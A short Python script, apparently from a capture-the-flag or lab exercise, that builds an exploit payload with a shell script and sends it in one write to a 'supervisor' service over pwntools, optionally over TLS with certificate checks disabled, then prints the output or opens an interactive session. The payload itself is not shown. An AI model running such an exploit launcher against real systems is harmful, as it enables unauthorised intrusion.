#!/usr/bin/env python3
import argparse
import ssl
import subprocess
from pathlib import Path

from pwn import context, remote

HERE = Path(__file__).resolve().parent
context.log_level = "error"


def main():
    ap = argparse.ArgumentParser(description="run the supervisor exploit")
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--ssl", action="store_true", help="wrap in TLS")
    ap.add_argument("-i", "--interactive", action="store_true")
    args = ap.parse_args()

    subprocess.run(["sh", "build.sh"], cwd=HERE, check=True)

    kw = {}
    if args.ssl:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        kw = {"ssl": True, "ssl_context": ctx, "sni": args.host}

    io = remote(args.host, args.port, **kw)
    # get_file() reads in 0x1000 blocks and stops at the first short read, so
    # the payload goes out in a single write and must not be chunked.
    io.send((HERE / "x").read_bytes())

    if args.interactive:
        io.interactive()
    else:
        print(io.recvall(timeout=120).decode("utf-8", "replace"), end="")


if __name__ == "__main__":
    main()
